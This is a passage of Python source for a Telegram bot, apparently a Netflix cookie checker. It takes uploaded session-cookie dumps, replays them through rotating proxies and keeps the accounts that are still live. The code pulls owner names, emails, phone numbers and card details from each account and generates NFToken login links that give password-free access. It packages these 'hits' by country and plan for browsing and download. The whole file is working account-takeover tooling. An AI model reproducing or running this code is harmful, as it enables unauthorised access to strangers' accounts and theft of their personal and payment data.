            "maskedCard": extract_first_match(response_text, [r'"__typename"\s*:\s*"GrowthCardPaymentMethod"[\s\S]*?"displayText"\s*:\s*"([^"]+)"', r'"paymentCardDisplayString"\s*:\s*"([^"]+)"', r'"lastFour"\s*:\s*"([^"]+)"', r'"maskedCard"\s*:\s*"([^"]+)"']),
            "phoneNumber": extract_first_match(response_text, [r'"phoneNumberDigits"\s*:\s*\{[\s\S]*?"value"\s*:\s*"([^"]+)"', r'"phoneNumber"\s*:\s*"([^"]+)"']),
            "phoneVerified": extract_bool_value(response_text, [r'"phoneVerified"\s*:\s*(true|false)', r'"isPhoneVerified"\s*:\s*(true|false)']),
            "videoQuality": extract_first_match(response_text, [r'videoQuality"\s*:\s*\{\s*"fieldType"\s*:\s*"String"\s*,\s*"value"\s*:\s*"([^"]+)"', r'"videoQuality"\s*:\s*"([^"]+)"', r'"quality"\s*:\s*"([^"]+)"']),
            "holdStatus": extract_bool_value(response_text, [r'"holdStatus"\s*:\s*(true|false)', r'"isUserOnHold"\s*:\s*(true|false)', r'"isOnHold"\s*:\s*(true|false)', r'"pastDue"\s*:\s*(true|false)']),
            "emailVerified": extract_bool_value(response_text, [r'"emailVerified"\s*:\s*(true|false)', r'"isEmailVerified"\s*:\s*(true|false)']),
            "profiles": extract_profile_names(response_text),
        }
        extracted = merge_info(graphql_info, extracted)
    if extra_member_by_text:
        extracted["isExtraMemberAccount"] = "Yes"
    if extracted.get("localizedPlanName"):
        extracted["localizedPlanName"] = extracted["localizedPlanName"].replace("miembro u00A0extra", "(Extra Member)")
    if not extracted.get("paymentMethodType"):
        extracted["paymentMethodType"] = extracted.get("paymentMethodExists")
    if extracted.get("maskedCard") and re.fullmatch(r"\d{4}", str(extracted["maskedCard"])):
        if extracted.get("paymentMethodType") in {None, "", "Yes"}:
            extracted["paymentMethodType"] = "CC"
    if extracted.get("holdStatus") is None:
        m_status = normalize_plan_key(extracted.get("membershipStatus"))
        if m_status == "current_member":
            extracted["holdStatus"] = "No"
        elif any(tok in m_status for tok in ("hold", "past_due", "payment_retry", "paused", "suspend")):
            extracted["holdStatus"] = "Yes"
    if extracted.get("emailVerified") is None and extracted.get("email"):
        extracted["emailVerified"] = "Yes"
    extracted["phoneDisplay"] = normalize_phone_number(extracted.get("phoneNumber"), extracted.get("countryOfSignup"))
    profiles = extracted.get("profiles")
    if profiles:
        extracted["profileCount"] = len([n for n in profiles.split(", ") if n])
        extracted["profilesDisplay"] = profiles
    else:
        extracted["profileCount"] = None
        extracted["profilesDisplay"] = None
    return extracted


def normalize_plan_key(plan_name):
    if not plan_name:
        return "unknown"
    simplified = unicodedata.normalize("NFKD", plan_name)
    simplified = "".join(ch for ch in simplified if not unicodedata.combining(ch))
    return re.sub(r"[^\w]+", "_", simplified.lower(), flags=re.UNICODE).strip("_") or "unknown"


def _int_or_none(value):
    cleaned = decode_netflix_value(value)
    if cleaned is None:
        return None
    try:
        return int(str(cleaned).strip())
    except Exception:
        match = re.search(r"\d+", str(cleaned))
        return int(match.group(0)) if match else None


def derive_plan_info(info, is_subscribed):
    raw_plan = decode_netflix_value(info.get("localizedPlanName"))
    raw_quality = decode_netflix_value(info.get("videoQuality"))
    streams = _int_or_none(info.get("maxStreams"))
    if not is_subscribed and not raw_plan:
        return "free", "Free"
    normalized = normalize_plan_key(raw_plan) if raw_plan else ""
    plan_aliases = {
        "premium": {"premium", "premium_extra_member", "extra_member_premium", "cao_cap", "高級", "高級方案", "高级", "ozel", "المميزة", "พรีเมียม", "프리미엄", "プレミアム", "פרימיום", "premium_plan"},
        "standard_with_ads": {"standard_with_ads", "standardwithads", "estandar_con_anuncios", "padrao_com_anuncios", "광고형_스탠다드", "standard_with_adverts", "standard_avec_pub", "standard_con_pubblicita", "standard_abo_mit_werbung", "広告付きスタンダード"},
        "standard": {"standard", "estandar", "estandar_plan", "標準方案", "标准", "standardowy", "padrao", "standart", "standar", "tieuchuan", "標準", "มาตรฐาน", "스탠다드", "スタンダード", "standaard", "القياسية"},
        "basic": {"basic", "basic_with_ads", "basico", "dasar", "basique", "basis", "基本", "基本方案", "베이직", "ベーシック", "temel", "พื้นฐาน", "podstawowy", "الاساسية", "base"},
        "mobile": {"ponsel", "mobile", "seluler", "movil", "มือถือ", "모바일", "モバイル"},
    }
    for canonical, aliases in plan_aliases.items():
        if normalized in aliases:
            return canonical, get_canonical_output_label(canonical)
    if streams is not None:
        quality_norm = normalize_plan_key(raw_quality) if raw_quality else ""
        if streams >= 4 or quality_norm in {"uhd", "ultra_hd", "4k"}:
            return "premium", "Premium"
        if streams >= 2 or quality_norm in {"hd", "full_hd"}:
            return "standard", "Standard"
        if streams == 1:
            return ("mobile", "Mobile") if normalized in {"ponsel", "mobile"} else ("basic", "Basic")
    if raw_plan:
        return normalize_plan_key(raw_plan), raw_plan
    return ("free", "Free") if not is_subscribed else ("unknown", "Unknown")


def is_extra_member_account(info):
    if not isinstance(info, dict):
        return False
    explicit = decode_netflix_value(info.get("isExtraMemberAccount"))
    if explicit:
        low = explicit.strip().lower()
        if low in {"yes", "true", "1"}:
            return True
        if low in {"no", "false", "0"}:
            return False
    for val in (decode_netflix_value(info.get("localizedPlanName")) or "", decode_netflix_value(info.get("membershipStatus")) or ""):
        if not val:
            continue
        low = val.lower()
        norm = normalize_plan_key(val)
        if any(m in low for m in ("extra member", "miembro extra", "membro extra", "assinante extra", "abbonato extra")):
            return True
        if any(m in norm for m in ("extra_member", "miembro_extra", "membro_extra", "assinante_extra")):
            return True
    return False


def is_subscribed_account(info):
    return normalize_plan_key((info or {}).get("membershipStatus")) == "current_member" or is_extra_member_account(info)


def is_on_hold_account(info):
    hold_value = format_boolean_label((info or {}).get("holdStatus"))
    if hold_value is not None:
        return hold_value == "Yes"
    membership_status = normalize_plan_key((info or {}).get("membershipStatus"))
    return any(tok in membership_status for tok in ("hold", "past_due", "payment_retry", "paused", "suspend"))


def create_nftoken(cookie_dict, attempts=1):
    netflix_id = decode_netflix_value(cookie_dict.get("NetflixId"))
    if not netflix_id:
        return None, "Missing required cookies for NFToken"
    headers = dict(NFTOKEN_HEADERS)
    headers["Cookie"] = f"NetflixId={netflix_id}"
    last_error = "NFToken API error"
    for _ in range(max(1, int(attempts))):
        try:
            response = requests.get(NFTOKEN_API_URL, params=NFTOKEN_QUERY_PARAMS, headers=headers, timeout=30, verify=False)
            if response.status_code != 200:
                last_error = str(response.status_code) if response.status_code in (403, 429) else "NFToken API error"
                continue
            data = response.json()
            token_data = ((((data.get("value") or {}).get("account") or {}).get("token") or {}).get("default") or {})
            token = decode_netflix_value(token_data.get("token"))
            if token:
                return {"token": token, "expires_at_utc": get_nftoken_expiry_utc(token_data.get("expires"))}, None
            last_error = "Token missing in response"
        except Exception as e:
            last_error = str(e)
    return None, last_error


def get_nftoken_mode(config):
    raw_value = config.get("nftoken", False)
    if isinstance(raw_value, bool):
        return "both" if raw_value else "false"
    raw_mode = str(raw_value).strip().lower()
    if raw_mode in {"false", "off", "none", "disabled", "0"}:
        return "false"
    if raw_mode in {"pc", "desktop", "computer"}:
        return "pc"
    if raw_mode in {"mobile", "phone"}:
        return "mobile"
    return "both"


def build_nftoken_links(token, mode):
    normalized_token = decode_netflix_value(token)
    normalized_mode = str(mode or "false").strip().lower()
    if not normalized_token or normalized_mode == "false":
        return []
    if normalized_mode == "pc":
        return [("🖥️ PC Login", f"https://netflix.com/?nftoken={normalized_token}")]
    if normalized_mode == "mobile":
        return [("📱 Phone Login", f"https://netflix.com/unsupported?nftoken={normalized_token}")]
    return [
        ("📱 Phone Login", f"https://netflix.com/unsupported?nftoken={normalized_token}"),
        ("🖥️ PC Login", f"https://netflix.com/login?nftoken={normalized_token}"),
        ("📺 TV Login", f"https://netflix.com/tv8?nftoken={normalized_token}"),
    ]


def get_nftoken_expiry_utc(expires=None):
    normalized = decode_netflix_value(expires)
    if isinstance(normalized, str) and normalized.isdigit():
        normalized = int(normalized)
    if isinstance(normalized, (int, float)):
        try:
            ts = int(normalized)
            if len(str(abs(ts))) == 13:
                ts //= 1000
            return datetime.fromtimestamp(ts, tz=timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")
        except Exception:
            pass
    return (datetime.now(timezone.utc) + timedelta(hours=1)).strftime("%Y-%m-%d %H:%M:%S UTC")


def has_usable_nftoken(nftoken_data):
    if not isinstance(nftoken_data, dict):
        return False
    token = decode_netflix_value(nftoken_data.get("token"))
    return bool(token and str(token).strip().lower() not in {"unavailable", "unknown", "none", "null", "false"})


def normalize_output_value(value, unknown_fallback="UNKNOWN", na_when_false=False):
    cleaned = decode_netflix_value(value)
    if cleaned is None or cleaned == "":
        return unknown_fallback
    if str(cleaned).strip().lower() in {"false", "none", "null"}:
        return "N/A" if na_when_false else unknown_fallback
    return cleaned


MONTH_ALIASES = {
    "january": 1, "jan": 1, "february": 2, "feb": 2, "march": 3, "april": 4, "apr": 4,
    "may": 5, "june": 6, "july": 7, "august": 8, "september": 9, "october": 10,
    "november": 11, "december": 12, "enero": 1, "febrero": 2, "marzo": 3, "abril": 4,
    "mayo": 5, "junio": 6, "julio": 7, "agosto": 8, "septiembre": 9, "octubre": 10,
    "noviembre": 11, "diciembre": 12,
}


def normalize_calendar_year(year):
    try:
        y = int(year)
        return y - 543 if 2400 <= y <= 2700 else y
    except Exception:
        return None


def parse_localized_date(cleaned):
    if not cleaned:
        return None
    for parser in ("%Y-%m-%d", "%Y-%m-%dT%H:%M:%S", "%Y-%m-%dT%H:%M:%S.%f", "%Y-%m-%dT%H:%M:%S.%f%z"):
        try:
            return datetime.strptime(cleaned, parser)
        except Exception:
            continue
    try:
        return datetime.fromisoformat(cleaned.replace("Z", "+00:00"))
    except Exception:
        pass
    nums = [int(p) for p in re.findall(r"\d+", cleaned)]
    if len(nums) >= 3:
        a, b, c = normalize_calendar_year(nums[0]), nums[1], normalize_calendar_year(nums[2])
        try:
            if 1900 <= a <= 3000 and 1 <= b <= 12 and 1 <= c <= 31:
                return datetime(a, b, c)
            if 1 <= a <= 31 and 1 <= b <= 12 and 1900 <= c <= 3000:
                return datetime(c, b, a)
        except Exception:
            pass
    raw_lower = cleaned.lower()
    month = next((m for alias, m in MONTH_ALIASES.items() if alias in raw_lower), None)
    if month is None:
        return None
    year = next((normalize_calendar_year(n) for n in nums if 1900 <= (normalize_calendar_year(n) or 0) <= 3000), None)
    if year is None:
        return None
    day = next((n for n in nums if normalize_calendar_year(n) != year and 1 <= n <= 31), 1)
    try:
        return datetime(year, month, day)
    except Exception:
        return None


def format_display_date(value):
    cleaned = decode_netflix_value(value)
    if not cleaned:
        return "UNKNOWN"
    parsed = parse_localized_date(cleaned)
    return parsed.strftime("%B %d, %Y").replace(" 0", " ") if parsed else cleaned


def format_member_since(value):
    cleaned = decode_netflix_value(value)
    if not cleaned:
        return "UNKNOWN"
    parsed = parse_localized_date(cleaned)
    return parsed.strftime("%B %Y") if parsed else cleaned


def normalize_phone_number(value, country_code=None):
    cleaned = decode_netflix_value(value)
    if not cleaned or str(cleaned).startswith("+"):
        return cleaned
    digits = re.sub(r"\D+", "", str(cleaned))
    if (decode_netflix_value(country_code) or "").strip().upper() == "IN" and digits.startswith("0") and len(digits) >= 10:
        return f"+91{digits.lstrip('0')}"
    return cleaned


def country_code_to_flag(country_code):
    raw = (decode_netflix_value(country_code) or "").strip().upper()
    if len(raw) == 2 and raw.isalpha():
        return "".join(chr(127397 + ord(ch)) for ch in raw)
    return ""


def format_country_with_flag(country_value, unknown_fallback="UNKNOWN"):
    norm = normalize_output_value(country_value, unknown_fallback=unknown_fallback)
    flag = country_code_to_flag(norm)
    return f"{norm} {flag}".strip() if flag else norm


def _escape_html(text):
    return str(text).replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")


def get_account_page(session, proxy=None, request_timeout=15, fallback_account_page=False):
    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
        "Accept-Encoding": "identity",
    }
    response = session.get("https://www.netflix.com/account/membership", headers=headers, proxies=proxy, timeout=request_timeout)
    if response.status_code == 200 and response.text:
        primary_info = extract_info(response.text)
        if not fallback_account_page or has_complete_account_info(primary_info):
            return response.text, response.status_code, primary_info
        fallback_info = None
        try:
            fb_resp = session.get("https://www.netflix.com/YourAccount", headers=headers, proxies=proxy, timeout=request_timeout)
            if fb_resp.status_code == 200 and fb_resp.text:
                fallback_info = extract_info(fb_resp.text)
        except Exception:
            pass
        return response.text, response.status_code, merge_info(primary_info, fallback_info)
    return response.text, response.status_code, None


def get_cookie_tasks_from_source(source_path):
    tasks = []
    if os.path.isfile(source_path):
        try:
            with open(source_path, "r", encoding="utf-8", errors="ignore") as f:
                content = f.read()
            bundles = extract_netflix_cookie_bundles(content)
            if not bundles:
                return [{"kind": "missing_cookies", "cookie_file": os.path.basename(source_path), "cookie_path": source_path}]
            total = len(bundles)
            for b in bundles:
                tasks.append({
                    "kind": "bundle",
                    "cookie_file": os.path.basename(source_path),
                    "cookie_path": source_path,
                    "bundle": b,
                    "bundle_index": b.get("index", 1),
                    "bundle_total": total,
                    "bundle_file": build_bundle_filename(os.path.basename(source_path), b.get("index", 1), total),
                    "bundle_label": build_bundle_display_name(os.path.basename(source_path), b.get("index", 1), total),
                })
        except Exception:
            return [{"kind": "read_error", "cookie_file": os.path.basename(source_path), "cookie_path": source_path}]
    return tasks


def format_cookie_file(info, cookie_content, config, is_subscribed, nftoken_data=None):
    nftoken_mode = get_nftoken_mode(config)
    divider = "-" * 98
    _, plan_label = derive_plan_info(info, is_subscribed)
    lines = [
        f"HIT 👇 :",
        f"Name: {normalize_output_value(info.get('accountOwnerName'))}",
        f"Email: {normalize_output_value(info.get('email'))}",
        f"Country: {normalize_output_value(info.get('countryOfSignup'))}",
        f"Plan: {normalize_output_value(plan_label)}",
        f"Member Since: {format_member_since(info.get('memberSince'))}",
        f"Next Billing: {format_display_date(info.get('nextBillingDate'))}",
        f"Payment: {normalize_output_value(info.get('paymentMethodType'), na_when_false=True)}",
        f"Quality: {normalize_output_value(info.get('videoQuality'))}",
        f"Streams: {normalize_output_value((info.get('maxStreams') or '').rstrip('}'))}",
        f"Price: {normalize_output_value(info.get('planPrice'), unknown_fallback='N/A')}",
        f"Profiles: {normalize_output_value(info.get('profilesDisplay'))}",
    ]
    if is_subscribed and nftoken_mode != "false" and has_usable_nftoken(nftoken_data):
        lines.extend(["", divider, "", "NFToken DETAILS :👇", f"NFToken: {nftoken_data['token']}"])
        for label, link in build_nftoken_links(nftoken_data["token"], nftoken_mode):
            lines.append(f"{label}: {link}")
        if nftoken_data.get("expires_at_utc"):
            lines.append(f"Valid Till (UTC): {nftoken_data['expires_at_utc']}")
    lines.extend(["", divider, "", "Netflix COOKIE :👇", "", cookie_content.strip(), ""])
    return "\n".join(lines)


# ----------------------------------------------------------------------
# NextGen Telegram Bot Core (Single File)
# ----------------------------------------------------------------------
def is_admin(user_id: int) -> bool:
    return not ADMIN_IDS or user_id in ADMIN_IDS


def load_db() -> dict:
    with DB_LOCK:
        if not DB_PATH.exists():
            return {"accounts": {}}
        try:
            return json.loads(DB_PATH.read_text(encoding="utf-8"))
        except Exception:
            return {"accounts": {}}


def save_db(data: dict) -> None:
    with DB_LOCK:
        tmp = DB_PATH.with_suffix(".tmp")
        tmp.write_text(json.dumps(data, indent=2, ensure_ascii=False), encoding="utf-8")
        os.replace(tmp, DB_PATH)


def is_current_subscription(info: dict) -> bool:
    if not is_subscribed_account(info):
        return False
    if is_on_hold_account(info):
        return False
    plan_key, _ = derive_plan_info(info, True)
    if plan_key not in ALLOWED_PLANS:
        return False
    next_billing = info.get("nextBillingDate")
    if not next_billing:
        return False
    parsed = parse_localized_date(str(next_billing))
    if parsed is None:
        return False
    today = datetime.now(timezone.utc).date()
    p_date = parsed.date() if parsed.tzinfo is None else parsed.astimezone(timezone.utc).date()
    return p_date >= today


def safe_extract_zip(zip_path: Path, dest_dir: Path) -> list[Path]:
    extracted = []
    dest_resolved = dest_dir.resolve()
    with zipfile.ZipFile(zip_path, "r") as zf:
        for member in zf.infolist():
            if member.is_dir():
                continue
            target = (dest_dir / member.filename).resolve()
            if not str(target).startswith(str(dest_resolved) + os.sep):
                continue
            target.parent.mkdir(parents=True, exist_ok=True)
            with zf.open(member) as src, open(target, "wb") as dst:
                shutil.copyfileobj(src, dst)
            if target.suffix.lower() in {".txt", ".json"}:
                extracted.append(target)
    return extracted


def collect_cookie_files(input_path: Path, work_dir: Path) -> list[Path]:
    files = []
    if input_path.suffix.lower() == ".zip":
        files.extend(safe_extract_zip(input_path, work_dir / "extracted"))
    elif input_path.suffix.lower() in {".txt", ".json"}:
        files.append(input_path)
    return files


def check_single_bundle(task: dict, config: dict) -> dict | None:
    bundle = task.get("bundle") or {}
    netscape = bundle.get("netscape_text", "")
    cookies = bundle.get("cookies") or cookies_dict_from_netscape(netscape)
    if not cookies or not has_required_netflix_cookies(cookies):
        return None

    timeout = int(config.get("performance", {}).get("request_timeout_seconds", 15))
    fallback = bool(config.get("performance", {}).get("fallback_account_page", False))
    retries = max(1, int(config.get("retries", {}).get("error_proxy_attempts", 3)))
    proxies = load_proxies()

    session = requests.Session()
    session.cookies.update(cookies)

    status_code = None
    response_text = None
    info = None

    for _ in range(retries):
        proxy = random.choice(proxies) if proxies else None
        try:
            response_text, status_code, info = get_account_page(
                session, proxy=proxy, request_timeout=timeout, fallback_account_page=fallback
            )
            if status_code == 200 and response_text:
                break
        except Exception:
            continue

    if status_code != 200 or not response_text:
        return None

    info = info or extract_info(response_text)
    if not is_current_subscription(info):
        return None

    plan_key, _ = derive_plan_info(info, True)
    if plan_key not in ALLOWED_PLANS:
        return None

    nftoken_data, _ = create_nftoken(cookies, attempts=config.get("retries", {}).get("nftoken_attempts", 1))
    links = build_nftoken_links((nftoken_data or {}).get("token"), NFTOKEN_MODE) if has_usable_nftoken(nftoken_data) else []

    country = (decode_netflix_value(info.get("countryOfSignup")) or "UNKNOWN").upper()
    email = decode_netflix_value(info.get("email")) or "unknown"
    acc_id = hashlib.sha1(f"{email}:{country}:{plan_key}".encode("utf-8")).hexdigest()[:12]

    country_dir = HITS_DIR / re.sub(r"[^A-Za-z0-9_-]", "_", country) / plan_key
    country_dir.mkdir(parents=True, exist_ok=True)
    hit_file = country_dir / f"{acc_id}.txt"
    formatted = format_cookie_file(info, netscape, config, True, nftoken_data)
    write_text_file_safely(str(hit_file), formatted)

    return {
        "id": acc_id,
        "user": normalize_output_value(info.get("accountOwnerName"), "Unknown"),
        "email": email,
        "country": country,
        "country_display": format_country_with_flag(country),
        "plan_key": plan_key,
        "plan": ALLOWED_PLANS[plan_key],
        "price": normalize_output_value(info.get("planPrice"), "N/A"),
        "created": format_member_since(info.get("memberSince")),
        "expiry": format_display_date(info.get("nextBillingDate")),
        "method": normalize_output_value(info.get("paymentMethodType"), "N/A", na_when_false=True),
        "quality": normalize_output_value(info.get("videoQuality"), "Unknown"),
        "screens": normalize_output_value(info.get("maxStreams"), "?"),
        "profiles": normalize_output_value(info.get("profilesDisplay"), "None"),
        "status": "Active",
        "file_path": str(hit_file),
        "links": links,
        "nftoken": (nftoken_data or {}).get("token"),
        "updated_at": datetime.now(timezone.utc).isoformat(),
    }


def build_hits_zip(job_id: str, records: list[dict]) -> Path:
    zip_path = ZIPS_DIR / f"hits_{job_id}.zip"
    with zipfile.ZipFile(zip_path, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        for rec in records:
            src = Path(rec["file_path"])
            if src.exists():
                arcname = f"{rec['country']}/{rec['plan_key']}/{rec['id']}_{re.sub(r'[^A-Za-z0-9._-]', '_', rec['email'])}.txt"
                zf.write(src, arcname=arcname)
    return zip_path


def format_account_card(rec: dict) -> str:
    links_txt = "\n".join(f"• <a href=\"{url}\">{label}</a>" for label, url in rec.get("links", []))
    links_block = f"\n🔗 <b>NF Links:</b>\n{links_txt}" if links_txt else ""
    return (
        "━━━━━━━━━━━━━━━━━━\n"
        f"👤 User: <code>{_escape_html(rec['user'])}</code>\n"
        f"🚩 Country: {_escape_html(rec['country_display'])}\n"
        f"💳 Plan: <code>{_escape_html(rec['plan'])}</code>\n"
        f"💰 Price: <code>{_escape_html(rec['price'])}</code>\n"
        f"📅 Created: {_escape_html(rec['created'])}\n"
        f"⏳ Expiry: {_escape_html(rec['expiry'])}\n"
        f"💳 Method: {_escape_html(rec['method'])}\n"
        f"🎬 Quality: <code>{_escape_html(rec['quality'])}</code>\n"
        f"📱 Screens: {_escape_html(rec['screens'])}\n"
        f"👥 Profiles: {_escape_html(rec['profiles'])}\n"
        f"🟢 Status: {_escape_html(rec['status'])}"
        f"{links_block}\n"
        "━━━━━━━━━━━━━━━━━━"
    )


def account_keyboard(acc_id: str) -> InlineKeyboardMarkup:
    rows = []
    if API_ID and API_HASH:
        rows.append([InlineKeyboardButton("Developer (API Auth)", callback_data=f"devauth:{acc_id}")])
    rows.append([InlineKeyboardButton("Developer Link", url=DEV_URL)])
    return InlineKeyboardMarkup(rows)


async def run_check_job(app: Application, chat_id: int, input_path: Path, job_id: str) -> None:
    loop = asyncio.get_running_loop()
    work_dir = WORK_DIR / job_id
    work_dir.mkdir(parents=True, exist_ok=True)
    config, _ = load_config()
    config["nftoken"] = NFTOKEN_MODE

    status_msg = await app.bot.send_message(chat_id, f"⏳ Job <code>{job_id}</code> started. Extracting...", parse_mode=ParseMode.HTML)

    def _worker():
        files = collect_cookie_files(input_path, work_dir)
        tasks = []
        for fpath in files:
            tasks.extend(get_cookie_tasks_from_source(str(fpath)))
        bundle_tasks = [t for t in tasks if t.get("kind") == "bundle"]

        hits = []
        with ThreadPoolExecutor(max_workers=THREADS) as pool:
            futs = [pool.submit(check_single_bundle, t, config) for t in bundle_tasks]
            for fut in futs:
                try:
                    res = fut.result()
                    if res:
                        hits.append(res)
                except Exception:
                    continue

        db = load_db()
        for rec in hits:
            db["accounts"][rec["id"]] = rec
        save_db(db)

        zip_path = build_hits_zip(job_id, hits) if hits else None
        return len(bundle_tasks), hits, zip_path

    try:
        total_bundles, hits, zip_path = await loop.run_in_executor(None, _worker)
        summary = (
            f"✅ Job <code>{job_id}</code> complete.\n"
            f"Bundles: <b>{total_bundles}</b> | Active Hits Stored: <b>{len(hits)}</b>\n"
            f"Threads: <b>{THREADS}</b> | Store: <code>{STORE_DIR}</code>"
        )
        await status_msg.edit_text(summary, parse_mode=ParseMode.HTML)
        if zip_path and zip_path.exists() and hits:
            with open(zip_path, "rb") as zf:
                await app.bot.send_document(chat_id, document=zf, filename=zip_path.name, caption=f"Hits ZIP ({len(hits)} active)")
    finally:
        shutil.rmtree(work_dir, ignore_errors=True)
        with JOB_LOCK:
            ACTIVE_JOBS.pop(job_id, None)


async def cmd_start(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    await update.message.reply_text(
        "🚀 <b>NextGen Netflix Bot Ready</b>\n"
        "Send a <b>.zip</b>, <b>.txt</b>, or <b>.json</b> cookie file to scan.\n"
        "Commands: /accounts, /stats, /zip, /auth, /help",
        parse_mode=ParseMode.HTML,
    )


async def cmd_help(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    await update.message.reply_text(
        "/accounts — browse stored active hits by country & plan\n"
        "/stats — current store counts\n"
        "/zip — download latest hits zip\n"
        "/auth — authenticate developer client with API_ID & API_HASH",
        parse_mode=ParseMode.HTML,
    )


async def cmd_stats(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    db = load_db()
    accs = list(db.get("accounts", {}).values())
    by_plan = {}
    for a in accs:
        by_plan[a["plan"]] = by_plan.get(a["plan"], 0) + 1
    lines = [f"Total stored active hits: <b>{len(accs)}</b>"]
    for k, v in sorted(by_plan.items()):
        lines.append(f"• {k}: <b>{v}</b>")
    await update.message.reply_text("\n".join(lines), parse_mode=ParseMode.HTML)


async def cmd_zip(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    zips = sorted(ZIPS_DIR.glob("hits_*.zip"), key=lambda p: p.stat().st_mtime, reverse=True)
    if not zips:
        await update.message.reply_text("No hits zip in store yet.")
        return
    latest = zips[0]
    with open(latest, "rb") as f:
        await update.message.reply_document(document=f, filename=latest.name)


async def cmd_accounts(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    db = load_db()
    accs = list(db.get("accounts", {}).values())
    if not accs:
        await update.message.reply_text("No active accounts stored.")
        return
    countries = sorted({a["country"] for a in accs})
    buttons = [
        [InlineKeyboardButton(f"{country_code_to_flag(c)} {c}".strip(), callback_data=f"cty:{c}")]
        for c in countries[:30]
    ]
    await update.message.reply_text("Select country:", reply_markup=InlineKeyboardMarkup(buttons))


async def cmd_auth(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not is_admin(update.effective_user.id):
        return
    if not API_ID or not API_HASH:
        await update.message.reply_text("API_ID or API_HASH missing in .env.")
        return
    uid = update.effective_user.id
    AUTH_SESSIONS[uid] = {"step": "phone"}
    await update.message.reply_text("Send phone number in international format (+1...).")


async def handle_document(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not is_admin(update.effective_user.id):
        return
    doc = update.message.document
    if not doc:
        return
    ext = Path(doc.file_name or "").suffix.lower()
    if ext not in {".zip", ".txt", ".json"}:
        await update.message.reply_text("Send .zip, .txt, or .json only.")
        return
    job_id = f"{int(time.time())}_{doc.file_unique_id[:6]}"
    local_path = UPLOADS_DIR / f"{job_id}{ext}"
    tg_file = await doc.get_file()
    await tg_file.download_to_drive(custom_path=str(local_path))
    with JOB_LOCK:
        ACTIVE_JOBS[job_id] = local_path
    asyncio.create_task(run_check_job(context.application, update.effective_chat.id, local_path, job_id))


async def handle_auth_text(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    uid = update.effective_user.id
    state = AUTH_SESSIONS.get(uid)
    if not state:
        return
    text = (update.message.text or "").strip()
    if state["step"] == "phone":
        client = TelegramClient(StringSession(), API_ID, API_HASH)
        await client.connect()
        sent = await client.send_code_request(text)
        AUTH_SESSIONS[uid] = {"step": "code", "client": client, "phone": text, "hash": sent.phone_code_hash}
        await update.message.reply_text("Code sent. Reply with the login code.")
    elif state["step"] == "code":
        client: TelegramClient = state["client"]
        try:
            await client.sign_in(state["phone"], text, phone_code_hash=state["hash"])
            session_str = client.session.save()
            (STORE_DIR / f"dev_session_{uid}.txt").write_text(session_str, encoding="utf-8")
            await client.disconnect()
            AUTH_SESSIONS.pop(uid, None)
            await update.message.reply_text("Authenticated. Session saved to store.")
        except Exception as e:
            await update.message.reply_text(f"Auth error: {e}")


async def on_callback(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    q = update.callback_query
    await q.answer()
    data = q.data or ""
    db = load_db()
    accs = db.get("accounts", {})

    if data.startswith("cty:"):
        cty = data.split(":", 1)[1]
        plans = sorted({a["plan_key"] for a in accs.values() if a["country"] == cty})
        buttons = [
            [InlineKeyboardButton(ALLOWED_PLANS[p], callback_data=f"pln:{cty}:{p}")]
            for p in plans if p in ALLOWED_PLANS
        ]
        await q.edit_message_text(f"Country: <b>{cty}</b> — select plan:", parse_mode=ParseMode.HTML, reply_markup=InlineKeyboardMarkup(buttons))

    elif data.startswith("pln:"):
        _, cty, plan_key = data.split(":", 2)
        matching = [a for a in accs.values() if a["country"] == cty and a["plan_key"] == plan_key]
        buttons = [
            [InlineKeyboardButton(a["email"], callback_data=f"acc:{a['id']}")]
            for a in matching[:30]
        ]
        await q.edit_message_text(f"{cty} / {ALLOWED_PLANS.get(plan_key, plan_key)}:", reply_markup=InlineKeyboardMarkup(buttons))

    elif data.startswith("acc:"):
        acc_id = data.split(":", 1)[1]
        rec = accs.get(acc_id)
        if not rec:
            await q.edit_message_text("Account not found.")
            return
        await q.message.reply_text(format_account_card(rec), parse_mode=ParseMode.HTML, reply_markup=account_keyboard(acc_id))

    elif data.startswith("devauth:"):
        acc_id = data.split(":", 1)[1]
        uid = q.from_user.id
        sess_file = STORE_DIR / f"dev_session_{uid}.txt"
        if not sess_file.exists():
            await q.message.reply_text("Run /auth first to authenticate API_ID & API_HASH.")
            return
        client = TelegramClient(StringSession(sess_file.read_text(encoding="utf-8")), API_ID, API_HASH)
        await client.connect()
        me = await client.get_me()
        await client.disconnect()
        await q.message.reply_text(f"Developer session active: <code>{me.id}</code> for account <code>{acc_id}</code>.", parse_mode=ParseMode.HTML)


async def post_init(app: Application) -> None:
    await app.bot.set_my_commands([
        BotCommand("start", "Start bot"),
        BotCommand("accounts", "Browse hits by country & plan"),
        BotCommand("stats", "Store counts"),
        BotCommand("zip", "Download latest hits zip"),
        BotCommand("auth", "Developer API auth"),
        BotCommand("help", "Command list"),
    ])


def main() -> None:
    if not BOT_TOKEN:
        raise RuntimeError("BOT_TOKEN is required")
    create_base_folders()
    app = Application.builder().token(BOT_TOKEN).post_init(post_init).build()
    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("help", cmd_help))
    app.add_handler(CommandHandler("stats", cmd_stats))
    app.add_handler(CommandHandler("zip", cmd_zip))
    app.add_handler(CommandHandler("accounts", cmd_accounts))
    app.add_handler(CommandHandler("auth", cmd_auth))
    app.add_handler(MessageHandler(filters.Document.ALL, handle_document))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_auth_text))
    app.add_handler(CallbackQueryHandler(on_callback))
    app.run_polling(drop_pending_updates=True)


if __name__ == "__main__":
    main()
